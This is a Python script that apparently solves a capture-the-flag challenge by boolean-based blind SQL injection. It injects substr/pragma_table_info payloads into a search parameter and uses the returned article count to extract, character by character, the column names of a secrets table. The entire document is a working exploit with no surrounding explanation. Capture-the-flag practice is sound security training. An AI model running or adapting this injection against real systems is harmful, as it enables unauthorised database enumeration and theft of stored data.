import requests
import re
import string
import urllib.parse

URL = "http://ssof2526.challenges.cwte.me:25262/?search="
CHARSET = string.ascii_lowercase + string.ascii_uppercase + string.digits + "_"

TABLE = "super_s_sof_secrets"
COUNT_RE = re.compile(r"(\d+)\s+articles", re.IGNORECASE)

def is_true(payload):
    encoded = urllib.parse.quote(payload, safe='')
    full_url = URL + encoded
    r = requests.get(full_url)
    m = COUNT_RE.search(r.text)
    return m and int(m.group(1)) > 0

def extract_column_name(offset):
    col_name = ""
    for pos in range(1, 40):
        found = False
        for c in CHARSET:
            payload = (
                "%' AND substr((SELECT name FROM pragma_table_info('{}') LIMIT 1 OFFSET {}),{},1)='{}' --"
                .format(TABLE, offset, pos, c)
            )
            if is_true(payload):
                col_name += c
                print(f"[+] offset={offset} pos={pos} -> {c} | {col_name}")
                found = True
                break
        if not found:
            break
    return col_name

columns = []
for off in range(0, 2):
    print("\n=== Trying column OFFSET", off)
    name = extract_column_name(off)
    if name:
        columns.append(name)
        print(f"[RESULT] column {off}: {name}")
    else:
        print(f"[RESULT] column {off}: (empty)")

print("\n==== ALL DISCOVERED COLUMNS ====")
for col in columns:
    print(" -", col)
